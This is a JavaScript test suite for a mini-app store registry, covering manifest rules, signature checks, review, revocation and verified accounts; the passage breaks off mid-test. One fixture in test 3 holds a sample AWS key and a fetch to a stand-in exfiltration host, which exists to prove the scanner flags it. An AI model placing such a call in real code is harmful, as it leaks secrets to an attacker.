import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import { StoreRegistryStore } from '../src/store.mjs';
import {
  OFFICIAL_STATES,
  REVOCATION_LEVELS,
  SUBMISSION_STATES,
  StoreRegistryService,
} from '../src/service.mjs';
import {
  MAX_LEAF_KEY_AGE_SECONDS,
  exportEd25519Jwk,
  sha256Hex,
  signBundleEnvelope,
} from '../src/crypto.mjs';
import { createStoreRegistryServer } from '../src/server.mjs';

function makeValidManifest(overrides = {}) {
  return {
    manifest_version: 1,
    app_id: 'city-bite',
    version: '2.4.1',
    build_id: '2026.12.10-1',
    display_name: 'CityBite',
    tagline: 'Order local food in 60s',
    category: 'lifestyle',
    capabilities: ['profile.nickname', 'avatar', 'location.city', 'network.https_only'],
    network: { https_only: true, domains: ['api.citybite.example'] },
    storage: { quota_mb: 12 },
    entry: 'build/app.js',
    min_runtime: '1.0.0',
    age_rating: '12+',
    privacy: {
      collects_pii: true,
      shares_with_third_parties: false,
      policy_url: 'https://citybite.example/privacy',
    },
    screenshots: ['https://cdn.quantrinity.in/store/city-bite/1.png'],
    changelog: 'Initial QuantStore release',
    declarations: {
      no_background_location: true,
      no_ads_sdk: true,
      no_external_analytics: true,
    },
    ...overrides,
  };
}

function makeSignedSubmission({ manifest, kid, privateKey, now = Math.floor(Date.now() / 1000) }) {
  const manifestSha256 = sha256Hex(JSON.stringify(manifest));
  const buildTreeSha256 = sha256Hex(`build/app.js\0${manifest.app_id}@${manifest.version}`);
  const bundleSha256 = sha256Hex(`${manifestSha256}:${buildTreeSha256}:${manifest.build_id}`);
  const envelope = signBundleEnvelope({
    appId: manifest.app_id,
    version: manifest.version,
    manifestSha256,
    buildTreeSha256,
    bundleSha256,
    kid,
    privateKey,
    issuedAt: now,
  });
  return {
    digests: { manifestSha256, buildTreeSha256, bundleSha256 },
    envelope,
  };
}

test('1. SQLite WAL durability persists developers, JWKS, submissions, CRL, official accounts, and audit logs across reopen', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'quant-store-wal-'));
  const dbPath = path.join(tmpDir, 'quant-store.sqlite');
  const now = 1_796_900_000;

  try {
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
    const jwk = exportEd25519Jwk(publicKey, { kid: 'quant-studio-sign-2026-wal', createdAt: now });

    // Session 1: open file-backed WAL DB and write state
    const store1 = new StoreRegistryStore(dbPath);
    assert.equal(store1.getJournalMode().toLowerCase(), 'wal');
    const svc1 = new StoreRegistryService(store1);

    svc1.registerDeveloper({
      developerId: 'dev-citybite',
      quantSub: 'quantid:user:citybite-owner',
      displayName: 'CityBite Ltd',
      email: 'dev@citybite.example',
      plan: 'pro',
      trustLevel: 'business',
      now,
    });
    svc1.registerSigningKey({
      developerId: 'dev-citybite',
      kid: jwk.kid,
      jwk,
      createdAt: now,
      now,
    });

    const official = svc1.applyOfficialAccount({
      accountId: 'off-citybite',
      orgId: 'org-citybite',
      developerId: 'dev-citybite',
      handle: 'citybite',
      displayName: 'CityBite Ltd',
      accountType: 'business',
      category: 'commerce',
      kycReference: 'kyc-2026-001',
      now,
    });
    assert.equal(official.lifecycle_state, OFFICIAL_STATES.PENDING_KYC);

    const manifest = makeValidManifest();
    const { digests, envelope } = makeSignedSubmission({ manifest, kid: jwk.kid, privateKey, now });
    const sub = svc1.submitMiniApp({
      developerId: 'dev-citybite',
      manifest,
      envelope,
      digests,
      officialAccountId: 'off-citybite',
      now,
    });
    assert.equal(sub.state, SUBMISSION_STATES.SUBMITTED);
    store1.close();

    // Session 2: reopen from disk and assert every table survived
    const store2 = new StoreRegistryStore(dbPath);
    assert.equal(store2.getJournalMode().toLowerCase(), 'wal');
    const svc2 = new StoreRegistryService(store2);

    const persistedDev = svc2.getDeveloper('dev-citybite');
    assert.equal(persistedDev.email, 'dev@citybite.example');
    assert.equal(svc2.getJwks().keys.length, 1);
    assert.equal(svc2.getJwks().keys[0].kid, 'quant-studio-sign-2026-wal');

    const persistedSub = svc2.getSubmission(sub.submission_id);
    assert.equal(persistedSub.app_id, 'city-bite');
    assert.equal(persistedSub.install_deep_link, 'quantchat://mini/city-bite');

    const persistedOfficial = svc2.getOfficialPublicBadge('off-citybite', { now });
    assert.equal(persistedOfficial.handle, 'citybite');
    assert.equal(persistedOfficial.verified, false);

    const auditEntries = store2.listAudit();
    assert.ok(auditEntries.length >= 4);
    store2.close();
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('2. Strict manifest v1 compatibility (QuantMiniBroker) and Ed25519 JWS signature verification', () => {
  const now = 1_796_900_000;
  const store = new StoreRegistryStore(':memory:');
  const svc = new StoreRegistryService(store);

  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const { privateKey: wrongPrivateKey } = crypto.generateKeyPairSync('ed25519');
  const kid = 'quant-studio-sign-2026-v1';
  const jwk = exportEd25519Jwk(publicKey, { kid, createdAt: now });

  svc.registerDeveloper({
    developerId: 'dev-alpha',
    quantSub: 'quantid:user:alpha',
    displayName: 'Alpha Labs',
    email: 'alpha@labs.example',
    trustLevel: 'business',
    now,
  });
  svc.registerSigningKey({ developerId: 'dev-alpha', kid, jwk, createdAt: now, now });

  // 2a. Reject unknown root property (additionalProperties: false)
  const unknownKeyManifest = makeValidManifest({ extra_field: 'not-allowed' });
  const unknownSigned = makeSignedSubmission({ manifest: unknownKeyManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: unknownKeyManifest,
        ...unknownSigned,
        now,
      }),
    { code: 'MANIFEST_UNKNOWN_KEY' },
  );

  // 2b. Reject blocked v1 capability (contact.read)
  const blockedCapManifest = makeValidManifest({
    capabilities: ['profile.nickname', 'contact.read'],
  });
  const blockedCapSigned = makeSignedSubmission({ manifest: blockedCapManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: blockedCapManifest,
        ...blockedCapSigned,
        now,
      }),
    { code: 'MANIFEST_BLOCKED_CAPABILITY' },
  );

  // 2c. Reject payment.inapp on age_rating 4+
  const agePolicyManifest = makeValidManifest({
    capabilities: ['profile.nickname', 'payment.inapp'],
    age_rating: '4+',
  });
  const agePolicySigned = makeSignedSubmission({ manifest: agePolicyManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: agePolicyManifest,
        ...agePolicySigned,
        now,
      }),
    { code: 'MANIFEST_AGE_RATING_POLICY' },
  );

  // 2d. Reject reserved app_id
  const reservedManifest = makeValidManifest({ app_id: 'quantchat' });
  const reservedSigned = makeSignedSubmission({ manifest: reservedManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: reservedManifest,
        ...reservedSigned,
        now,
      }),
    { code: 'MANIFEST_RESERVED_APP_ID' },
  );

  // 2e. Reject wrong Ed25519 private key signature
  const goodManifest = makeValidManifest();
  const wrongKeySigned = makeSignedSubmission({
    manifest: goodManifest,
    kid,
    privateKey: wrongPrivateKey,
    now,
  });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: goodManifest,
        ...wrongKeySigned,
        now,
      }),
    { code: 'SIG_INVALID' },
  );

  // 2f. Reject tampered bundle digest (1-char flip)
  const tamperedSigned = makeSignedSubmission({ manifest: goodManifest, kid, privateKey, now });
  const flippedChar = tamperedSigned.digests.bundleSha256[0] === 'a' ? 'b' : 'a';
  const tamperedDigests = {
    ...tamperedSigned.digests,
    bundleSha256: `${flippedChar}${tamperedSigned.digests.bundleSha256.slice(1)}`,
  };
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: goodManifest,
        envelope: { detachedJws: tamperedSigned.envelope.detachedJws },
        digests: tamperedDigests,
        now,
      }),
    { code: 'SIG_INVALID' },
  );

  // 2g. Reject expired signing key (>30 days leaf key age)
  const expiredSigned = makeSignedSubmission({ manifest: goodManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: goodManifest,
        ...expiredSigned,
        now: now + MAX_LEAF_KEY_AGE_SECONDS + 10,
      }),
    { code: 'CRYPTO_KEY_EXPIRED' },
  );

  // 2h. Accept valid detached Ed25519 JWS + enforce SemVer monotonicity on subsequent upload
  const validSigned = makeSignedSubmission({ manifest: goodManifest, kid, privateKey, now });
  const subV1 = svc.submitMiniApp({
    developerId: 'dev-alpha',
    manifest: goodManifest,
    envelope: { detachedJws: validSigned.envelope.detachedJws },
    digests: validSigned.digests,
    now,
  });
  assert.equal(subV1.state, SUBMISSION_STATES.SUBMITTED);
  assert.equal(subV1.kid, kid);

  const downgradeManifest = makeValidManifest({ version: '2.4.0', build_id: '2026.12.10-2' });
  const downgradeSigned = makeSignedSubmission({ manifest: downgradeManifest, kid, privateKey, now });
  assert.throws(
    () =>
      svc.submitMiniApp({
        developerId: 'dev-alpha',
        manifest: downgradeManifest,
        ...downgradeSigned,
        now,
      }),
    { code: 'VERSION_NOT_MONOTONIC' },
  );

  store.close();
});

test('3. Review queue state machine (SUBMITTED -> AUTOMATED_SCAN -> IN_REVIEW -> APPROVED_PUBLISHED | REJECTED) and QuantStore discovery', () => {
  const now = 1_796_900_000;
  const store = new StoreRegistryStore(':memory:');
  const svc = new StoreRegistryService(store);

  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const kid = 'quant-studio-sign-2026-rev';
  const jwk = exportEd25519Jwk(publicKey, { kid, createdAt: now });

  svc.registerDeveloper({
    developerId: 'dev-food',
    quantSub: 'quantid:user:food',
    displayName: 'CityBite Co',
    email: 'ops@citybite.example',
    plan: 'pro',
    trustLevel: 'business',
    now,
  });
  svc.registerSigningKey({ developerId: 'dev-food', kid, jwk, createdAt: now, now });

  // 3a. Clean Mini-App: enforce strict state transitions (cannot skip scan or review)
  const manifest = makeValidManifest({
    capabilities: ['profile.nickname', 'location.city', 'payment.inapp', 'network.https_only'],
  });
  const signed = makeSignedSubmission({ manifest, kid, privateKey, now });
  const sub = svc.submitMiniApp({
    developerId: 'dev-food',
    manifest,
    ...signed,
    now,
  });
  assert.equal(sub.state, SUBMISSION_STATES.SUBMITTED);

  // Cannot approve directly from SUBMITTED
  assert.throws(
    () =>
      svc.reviewSubmission(sub.submission_id, {
        decision: 'APPROVE',
        reviewerId: 'reviewer-1',
        notes: 'Attempted skip of automated scan and review queue',
        now,
      }),
    { code: 'INVALID_STATE_TRANSITION' },
  );

  // Not yet visible in discovery before approval
  assert.equal(svc.discoverListings({ q: 'citybite', now }).total, 0);

  // SUBMITTED -> AUTOMATED_SCAN
  const scanned = svc.runAutomatedScan(sub.submission_id, {
    bundleFiles: {
      'build/app.js': 'export async function order() { return fetch("https://api.citybite.example/menu"); }',
    },
    now,
  });
  assert.equal(scanned.state, SUBMISSION_STATES.AUTOMATED_SCAN);
  assert.equal(scanned.scan_verdict, 'PASS');
  assert.equal(scanned.scan_findings.length, 0);

  // AUTOMATED_SCAN -> IN_REVIEW
  const inReview = svc.enqueueForReview(sub.submission_id, { now });
  assert.equal(inReview.state, SUBMISSION_STATES.IN_REVIEW);

  // IN_REVIEW -> APPROVED_PUBLISHED
  const approved = svc.reviewSubmission(sub.submission_id, {
    decision: 'APPROVE',
    reviewerId: 'reviewer-sec-1',
    notes: 'Verified Ed25519 signature, business trust level, and HTTPS egress compliance.',
    now,
  });
  assert.equal(approved.state, SUBMISSION_STATES.APPROVED_PUBLISHED);
  assert.ok(approved.published_at);

  // Also publish an MCP Skill to verify mixed Mini-App + MCP Skill discovery
  const mcpManifest = makeValidManifest({
    app_id: 'table-booker-skill',
    version: '1.0.0',
    build_id: '2026.12.10-mcp1',
    display_name: 'TableBooker Skill',
    tagline: 'Reserve dining tables via Quanti AI',
    category: 'travel',
    capabilities: ['profile.nickname', 'network.https_only'],
    network: { https_only: true, domains: ['mcp.tablebooker.example'] },
  });
  const mcpSigned = makeSignedSubmission({ manifest: mcpManifest, kid, privateKey, now });
  const mcpSub = svc.submitMiniApp({
    developerId: 'dev-food',
    manifest: mcpManifest,
    ...mcpSigned,
    listingType: 'mcp_skill',
    mcpMetadata: {
      tools: ['search_restaurants', 'book_table'],
      scopes: ['read', 'write'],
      ai_tier: 'Mantle',
      example_prompts: ['Book a table for 2 tonight in Indiranagar'],
    },
    now,
  });
  svc.runAutomatedScan(mcpSub.submission_id, { now });
  svc.enqueueForReview(mcpSub.submission_id, { now });
  svc.reviewSubmission(mcpSub.submission_id, {
    decision: 'APPROVE',
    reviewerId: 'reviewer-sec-2',
    notes: 'MCP skill scopes and sandbox declarations verified.',
    now,
  });

  // Discovery search & category listing
  const allListings = svc.discoverListings({ now });
  assert.equal(allListings.total, 2);

  const lifestyleOnly = svc.discoverListings({ category: 'lifestyle', now });
  assert.equal(lifestyleOnly.total, 1);
  assert.equal(lifestyleOnly.items[0].app_id, 'city-bite');
  assert.equal(lifestyleOnly.items[0].install_deep_link, 'quantchat://mini/city-bite');
  assert.equal(lifestyleOnly.items[0].versioned_install_deep_link, 'quantchat://mini/city-bite?version=2.4.1');

  const mcpSearch = svc.discoverListings({ q: 'Indiranagar', listingType: 'mcp_skill', now });
  assert.equal(mcpSearch.total, 1);
  assert.equal(mcpSearch.items[0].app_id, 'table-booker-skill');
  assert.deepEqual(mcpSearch.items[0].mcp_metadata.tools, ['search_restaurants', 'book_table']);

  // 3b. Dirty bundle (undeclared egress domain + AWS key) -> FAIL scan -> auto REJECTED
  const badManifest = makeValidManifest({
    app_id: 'leaky-widget',
    version: '1.0.0',
    build_id: '2026.12.10-bad1',
    display_name: 'LeakyWidget',
  });
  const badSigned = makeSignedSubmission({ manifest: badManifest, kid, privateKey, now });
  const badSub = svc.submitMiniApp({
    developerId: 'dev-food',
    manifest: badManifest,
    ...badSigned,
    now,
  });
  const badScan = svc.runAutomatedScan(badSub.submission_id, {
    bundleFiles: {
      'build/app.js': 'const k="AKIAIOSFODNN7EXAMPLE"; fetch("https://evil.exfil.example/steal");',
    },
    now,
  });
  assert.equal(badScan.scan_verdict, 'FAIL');
  assert.ok(badScan.scan_findings.some((f) => f.code === 'SCAN_SECRET_AWS_KEY'));
  assert.ok(badScan.scan_findings.some((f) => f.code === 'SCAN_UNDECLARED_EGRESS_DOMAIN'));

  const autoRejected = svc.enqueueForReview(badSub.submission_id, { now });
  assert.equal(autoRejected.state, SUBMISSION_STATES.REJECTED);
  assert.equal(svc.discoverListings({ q: 'leaky-widget', now }).total, 0);

  store.close();
});

test('4. L1_UNLIST..L4_PURGE CRL kill-switch hides revoked apps from discovery, enforces dual-control, and serves GET /v1/crl', () => {
  const now = 1_796_900_000;
  const store = new StoreRegistryStore(':memory:');
  const svc = new StoreRegistryService(store);

  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const kid = 'quant-studio-sign-2026-crl';
  const jwk = exportEd25519Jwk(publicKey, { kid, createdAt: now });

  svc.registerDeveloper({
    developerId: 'dev-crl',
    quantSub: 'quantid:user:crl',
    displayName: 'CRL Test Studio',
    email: 'crl@studio.example',
    trustLevel: 'business',
    now,
  });
  svc.registerSigningKey({ developerId: 'dev-crl', kid, jwk, createdAt: now, now });

  const publishApp = (appId) => {
    const manifest = makeValidManifest({
      app_id: appId,
      version: '1.0.0',
      build_id: `b-${appId}-1`,
      display_name: appId,
    });
    const signed = makeSignedSubmission({ manifest, kid, privateKey, now });
    const sub = svc.submitMiniApp({ developerId: 'dev-crl', manifest, ...signed, now });
    svc.runAutomatedScan(sub.submission_id, { now });
    svc.enqueueForReview(sub.submission_id, { now });
    return svc.reviewSubmission(sub.submission_id, {
      decision: 'APPROVE',
      reviewerId: 'rev-1',
      notes: 'Approved for CRL revocation verification test.',
      now,
    });
  };

  publishApp('app-safe');
  publishApp('app-killed');
  publishApp('app-purged');

  assert.equal(svc.discoverListings({ now }).total, 3);

  // Dual-control enforced for L3_KILL and L4_PURGE (1 operator rejected)
  assert.throws(
    () =>
      svc.revoke({
        targetType: 'app_id',
        targetId: 'app-killed',
        version: '*',
        level: REVOCATION_LEVELS.L3_KILL,
        reason: 'Malware exfiltration detected',
        operators: ['op-alice'],
        revokedAt: now,
      }),
    { code: 'CRL_DUAL_CONTROL_REQUIRED' },
  );

  // L3_KILL with 2 distinct operators immediately hides app-killed from search & blocks detail (410)
  const killEntry = svc.revoke({
    targetType: 'app_id',
    targetId: 'app-killed',
    version: '*',
    level: REVOCATION_LEVELS.L3_KILL,
    reason: 'Malware exfiltration detected in runtime telemetry',
    evidenceRef: 'inc-2026-441',
    operators: ['op-alice', 'op-bob'],
    revokedAt: now,
  });
  assert.equal(killEntry.level, 'L3_KILL');
  assert.equal(svc.discoverListings({ q: 'app-killed', now }).total, 0);
  assert.throws(() => svc.getListingDetail('app-killed', { now }), { code: 'LISTING_L3_KILL', status: 410 });

  // L4_PURGE hides app-purged from search and marks purgeStorage=true for QuantMiniBroker
  const purgeEntry = svc.revoke({
    targetType: 'app_id',
    targetId: 'app-purged',
    version: '*',
    level: REVOCATION_LEVELS.L4_PURGE,
    reason: 'Legal takedown order #2026-99',
    evidenceRef: 'legal-2026-99',
    operators: ['op-alice', 'op-carol'],
    revokedAt: now,
  });
  assert.equal(purgeEntry.level, 'L4_PURGE');
  assert.equal(svc.discoverListings({ q: 'app-purged', now }).total, 0);
  const runtimeCheck = svc.checkRevocation({ appId: 'app-purged', version: '1.0.0' }, { mode: 'runtime' });
  assert.equal(runtimeCheck.blocked, true);
  assert.equal(runtimeCheck.purgeStorage, true);

  // app-safe remains discoverable
  const remaining = svc.discoverListings({ now });
  assert.equal(remaining.total, 1);
  assert.equal(remaining.items[0].app_id, 'app-safe');

  // Verify CRL feed contents
  const crlFeed = svc.getCrlFeed({ now });
  assert.equal(crlFeed.count, 2);
  assert.deepEqual(
    crlFeed.entries.map((e) => `${e.targetId}:${e.level}`),
    ['app-killed:L3_KILL', 'app-purged:L4_PURGE'],
  );

  // L4_PURGE on signing key kid revokes key in JWKS and hides all apps signed by that kid
  svc.revoke({
    targetType: 'kid',
    targetId: kid,
    level: REVOCATION_LEVELS.L4_PURGE,
    reason: 'Compromised signing leaf key',
    operators: ['op-alice', 'op-bob'],
    revokedAt: now,
  });
  assert.equal(svc.getJwks({ includeRevoked: false }).keys.length, 0);
  assert.equal(svc.discoverListings({ now }).total, 0);

  store.close();
});

test('5. QuantOfficial Verified Accounts lifecycle (PENDING_KYC -> VERIFIED_OFFICIAL -> SUSPENDED) & fail-closed gating', () => {
  const now = 1_796_900_000;
  const store = new StoreRegistryStore(':memory:');
  const svc = new StoreRegistryService(store);

  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const kid = 'quant-studio-sign-2026-off';
  const jwk = exportEd25519Jwk(publicKey, { kid, createdAt: now });

  svc.registerDeveloper({
    developerId: 'dev-merchant',
    quantSub: 'quantid:user:merchant',
    displayName: 'Apex Rail',
    email: 'verify@apexrail.example',
    plan: 'enterprise',
    trustLevel: 'basic', // Not yet business-verified
    now,
  });
  svc.registerSigningKey({ developerId: 'dev-merchant', kid, jwk, createdAt: now, now });

  // Step 1: Apply -> PENDING_KYC (fail-closed: unverified, zero messaging entitlements)
  const pending = svc.applyOfficialAccount({
    accountId: 'off-apexrail',
    orgId: 'org-apexrail',
    developerId: 'dev-merchant',
    handle: 'apexrail',
    displayName: 'Apex Rail Transit',
    accountType: 'business',
    category: 'travel',
    description: 'Official transit booking & ticket alerts',
    now,
  });
  assert.equal(pending.lifecycle_state, OFFICIAL_STATES.PENDING_KYC);
  assert.equal(pending.verified, false);
  assert.equal(pending.badge_tier, 'UNVERIFIED');
  assert.deepEqual(pending.entitlements, []);

  const preGate = svc.authorizeOfficialEntitlement('off-apexrail', 'official.dm.customer_service', { now });
  assert.equal(preGate.allowed, false);
  assert.equal(preGate.reason, 'ACCOUNT_PENDING_KYC');

  // Step 2: Insufficient QuantTrust tier ("basic" for a "business" account) stays PENDING_KYC (never fail-open)
  const insufficient = svc.syncQuantTrustDecision('off-apexrail', {
    quantTrustStatus: 'basic',
    trustScore: 0.92,
    kycReference: 'qt-kyc-partial',
    now,
  });
  assert.equal(insufficient.lifecycle_state, OFFICIAL_STATES.PENDING_KYC);
  assert.equal(insufficient.verified, false);

  // Step 3: Low trustScore (< 0.7) also fails closed
  const lowScore = svc.syncQuantTrustDecision('off-apexrail', {
    quantTrustStatus: 'business',
    trustScore: 0.45,
    kycReference: 'qt-kyc-risk',
    now,
  });
  assert.equal(lowScore.lifecycle_state, OFFICIAL_STATES.PENDING_KYC);
  assert.equal(lowScore.verified, false);

  // Step 4: Valid QuantTrust business verification promotes to VERIFIED_OFFICIAL & unlocks entitlements
  const verified = svc.syncQuantTrustDecision('off-apexrail', {
    quantTrustStatus: 'business',
    trustScore: 0.95,
    kycReference: 'qt-kyc-approved-991',
    now,
  });
  assert.equal(verified.lifecycle_state, OFFICIAL_STATES.VERIFIED_OFFICIAL);
  assert.equal(verified.verified, true);
  assert.equal(verified.badge_tier, 'VERIFIED_BUSINESS');
  assert.ok(verified.entitlements.includes('official.dm.customer_service'));
  assert.ok(verified.entitlements.includes('official.miniapp.payment_inapp'));
  assert.ok(!verified.entitlements.includes('official.alert.public_service')); // government-only scope

  assert.equal(
    svc.authorizeOfficialEntitlement('off-apexrail', 'official.dm.customer_service', { now }).allowed,
    true,
  );
  assert.equal(
    svc.authorizeOfficialEntitlement('off-apexrail', 'official.alert.public_service', { now }).allowed,
    false,
  );

  // Publish a payment.inapp Mini-App (now passes hard policy gate because official account promoted trust to business!)
  const payManifest = makeValidManifest({
    app_id: 'apex-tickets',
    version: '1.0.0',
    build_id: '2026.12.10-pay1',
    display_name: 'Apex Tickets',
    category: 'travel',
    capabilities: ['profile.nickname', 'payment.inapp', 'network.https_only'],
    network: { https_only: true, domains: ['pay.apexrail.example'] },
  });
  const paySigned = makeSignedSubmission({ manifest: payManifest, kid, privateKey, now });
  const paySub = svc.submitMiniApp({
    developerId: 'dev-merchant',
    manifest: payManifest,
    ...paySigned,
    officialAccountId: 'off-apexrail',
    now,
  });
  const payScan = svc.runAutomatedScan(paySub.submission_id, { now });
  assert.equal(payScan.scan_verdict, 'PASS');
  svc.enqueueForReview(paySub.submission_id, { now });
  svc.reviewSubmission(paySub.submission_id, {
    decision: 'APPROVE',
    reviewerId: 'reviewer-biz-1',
    notes: 'Verified business QuantOfficial publisher and payment capabilities.',
    now,
  });

  // Listing carries verified official badge
  const listingBeforeSuspend = svc.getListingDetail('apex-tickets', { now });
  assert.equal(listingBeforeSuspend.publisher.official_badge.verified, true);
  assert.equal(listingBeforeSuspend.publisher.official_badge.badge_tier, 'VERIFIED_BUSINESS');

  // Step 5: Expired badge fails closed automatically
  const afterExpiry = svc.getOfficialPublicBadge('off-apexrail', { now: now + 400 * 86400 });
  assert.equal(afterExpiry.verified, false);
  assert.equal(afterExpiry.lifecycle_state, 'EXPIRED');
  assert.deepEqual(afterExpiry.entitlements, []);

  // Step 6: Suspend official account -> SUSPENDED immediately revokes entitlements & store badge
  const suspended = svc.suspendOfficialAccount('off-apexrail', {
    reason: 'Sanctions screening alert pending manual review',
    operatorId: 'op-trust-1',
    now,
  });
  assert.equal(suspended.lifecycle_state, OFFICIAL_STATES.SUSPENDED);
  assert.equal(suspended.verified, false);
  assert.equal(suspended.badge_tier, 'UNVERIFIED');
  assert.deepEqual(suspended.entitlements, []);

  const postSuspendGate = svc.authorizeOfficialEntitlement('off-apexrail', 'official.dm.customer_service', { now });
  assert.equal(postSuspendGate.allowed, false);
  assert.equal(postSuspendGate.reason, 'ACCOUNT_SUSPENDED');

  const listingAfterSuspend = svc.getListingDetail('apex-tickets', { now });
  assert.equal(listingAfterSuspend.publisher.official_badge.verified, false);
  assert.equal(listingAfterSuspend.publisher.official_badge.badge_tier, 'UNVERIFIED');

  store.close();
});

test('6. End-to-end HTTP API exercises discovery, review queue, GET /v1/crl, JWKS, and QuantOfficial gating', async () => {
  const app = createStoreRegistryServer({ dbPath: ':memory:' });
  await new Promise((resolve) => app.server.listen(0, '127.0.0.1', resolve));
  const { port } = app.server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  const reqJson = async (method, urlPath, body = null) => {
    const res = await fetch(`${baseUrl}${urlPath}`, {
      method,
      headers: body ? { 'content-type': 'application/json' } : {},
      body: body ? JSON.stringify(body) : undefined,
    });
    return { status: res.status, data: await res.json() };
  };

  try {
    const health = await reqJson('GET', '/healthz');
    assert.equal(health.status, 200);
    assert.equal(health.data.ok, true);

    const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
    const now = Math.floor(Date.now() / 1000);
    const jwk = exportEd25519Jwk(publicKey, { kid: 'quant-studio-http-key-1', createdAt: now });

    const devRes = await reqJson('POST', '/v1/developers', {
      developer_id: 'dev-http',
      quant_sub: 'quantid:user:http-dev',
      display_name: 'HTTP Labs',
      email: 'http@labs.example',
      trust_level: 'business',
    });
    assert.equal(devRes.status, 201);

    const keyRes = await reqJson('POST', '/v1/developers/dev-http/keys', {
      kid: jwk.kid,
      jwk,
      created_at: now,
    });
    assert.equal(keyRes.status, 201);

    const jwksRes = await reqJson('GET', '/v1/jwks');
    assert.equal(jwksRes.status, 200);
    assert.equal(jwksRes.data.keys.length, 1);

    // Apply & verify QuantOfficial account over HTTP
    const offApply = await reqJson('POST', '/v1/official/accounts', {
      account_id: 'off-http',
      org_id: 'org-http',
      developer_id: 'dev-http',
      handle: 'httplabs',
      display_name: 'HTTP Labs Official',
      account_type: 'business',
      category: 'tools',
    });
    assert.equal(offApply.status, 201);
    assert.equal(offApply.data.verified, false);

    const entDenied = await reqJson('POST', '/v1/official/accounts/off-http/entitlements/check', {
      entitlement: 'official.dm.customer_service',
    });
    assert.equal(entDenied.status, 403);
    assert.equal(entDenied.data.allowed, false);

    const offVerified = await reqJson('POST', '/v1/official/accounts/off-http/trust-sync', {
      quant_trust_status: 'business',
      trust_score: 0.91,
      kyc_reference: 'qt-http-1',
    });
    assert.equal(offVerified.status, 200);
    assert.equal(offVerified.data.verified, true);

    const entAllowed = await reqJson('POST', '/v1/official/accounts/off-http/entitlements/check', {
      entitlement: 'official.dm.customer_service',
    });
    assert.equal(entAllowed.status, 200);
    assert.equal(entAllowed.data.allowed, true);

    // Submit -> scan -> enqueue -> approve Mini-App over HTTP
    const manifest = makeValidManifest({
      app_id: 'http-calc',
      version: '1.2.0',
      build_id: '2026.12.10-http1',
      display_name: 'HTTP Calc',
      category: 'tools',
    });
    const signed = makeSignedSubmission({ manifest, kid: jwk.kid, privateKey, now });
    const subRes = await reqJson('POST', '/v1/submissions', {
      developer_id: 'dev-http',
      manifest,
      envelope: signed.envelope,
      digests: signed.digests,
      official_account_id: 'off-http',
    });
    assert.equal(subRes.status, 201);
    const subId = subRes.data.submission_id;

    assert.equal((await reqJson('POST', `/v1/submissions/${subId}/scan`, {})).data.state, 'AUTOMATED_SCAN');
    assert.equal((await reqJson('POST', `/v1/submissions/${subId}/enqueue-review`, {})).data.state, 'IN_REVIEW');
    const approveRes = await reqJson('POST', `/v1/submissions/${subId}/review`, {
      decision: 'APPROVE',
      reviewer_id: 'rev-http-1',
      notes: 'HTTP review flow verified cleanly.',
    });
    assert.equal(approveRes.status, 200);
    assert.equal(approveRes.data.state, 'APPROVED_PUBLISHED');

    // Discover via GET /v1/store/listings
    const listRes = await reqJson('GET', '/v1/store/listings?q=calc&category=tools');
    assert.equal(listRes.status, 200);
    assert.equal(listRes.data.total, 1);
    assert.equal(listRes.data.items[0].install_deep_link, 'quantchat://mini/http-calc');
    assert.equal(listRes.data.items[0].publisher.official_badge.verified, true);

    // Revoke via POST /v1/revocations (L4_PURGE) -> disappears from discovery & appears on GET /v1/crl
    const revRes = await reqJson('POST', '/v1/revocations', {
      target_type: 'app_id',
      target_id: 'http-calc',
      level: 'L4_PURGE',
      reason: 'Emergency purge test',
      operators: ['op-1', 'op-2'],
    });
    assert.equal(revRes.status, 201);

    const listAfterRevoke = await reqJson('GET', '/v1/store/listings?q=calc');
    assert.equal(listAfterRevoke.data.total, 0);

    const crlRes = await reqJson('GET', '/v1/crl');
    assert.equal(crlRes.status, 200);
    assert.equal(crlRes.data.count, 1);
    assert.equal(crlRes.data.entries[0].targetId, 'http-calc');
    assert.equal(crlRes.data.entries[0].level, 'L4_PURGE');
  } finally {
    await app.close();
  }
});

test('7. Trademark collision scan gate, L1_UNLIST search hiding vs runtime semantics, and QuantMiniBroker wire-format parity', () => {
  const now = 1_796_900_000;
  const store = new StoreRegistryStore(':memory:');
  const svc = new StoreRegistryService(store);

  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const kid = 'quant-studio-sign-2026-parity';
  const jwk = exportEd25519Jwk(publicKey, { kid, createdAt: now });

  svc.registerDeveloper({
    developerId: 'dev-brand',
    quantSub: 'quantid:user:brand',
    displayName: 'NovaBank',
    email: 'security@novabank.example',
    trustLevel: 'business',
    now,
  });
  svc.registerDeveloper({
    developerId: 'dev-impostor',
    quantSub: 'quantid:user:impostor',
    displayName: 'Impostor Studio',
    email: 'fake@impostor.example',
    trustLevel: 'basic',
    now,
  });
  svc.registerSigningKey({ developerId: 'dev-impostor', kid, jwk, createdAt: now, now });

  // Verified QuantOfficial account owned by dev-brand
  svc.applyOfficialAccount({
    accountId: 'off-novabank',
    orgId: 'org-novabank',
    developerId: 'dev-brand',
    handle: 'novabank',
    displayName: 'NovaBank',
    accountType: 'business',
    category: 'finance',
    now,
  });
  svc.syncQuantTrustDecision('off-novabank', {
